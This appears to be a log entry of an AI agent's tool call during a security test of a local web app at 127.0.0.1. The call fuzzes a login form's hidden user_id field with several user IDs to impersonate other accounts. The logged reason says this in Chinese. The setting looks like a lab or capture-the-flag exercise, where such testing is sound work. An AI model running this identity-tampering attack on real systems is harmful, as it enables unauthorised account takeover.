# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"篡改 hidden user_id 尝试冒用其他用户身份登录","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"test","user_id":"{{params(uid)}}","username":"test"},"fuzztag":true,"max-body-size":800,"max-requests":6,"method":"POST","regexp-match":"Welcome[^\u003c]*|error|Invalid[^\u003c]*","timeout":10,"url":"http://127.0.0.1:32909/password/test","variables":{"uid":["10032","10031","10033","10001","1"]}},"identifier":"fuzz_password_user_id"}
```

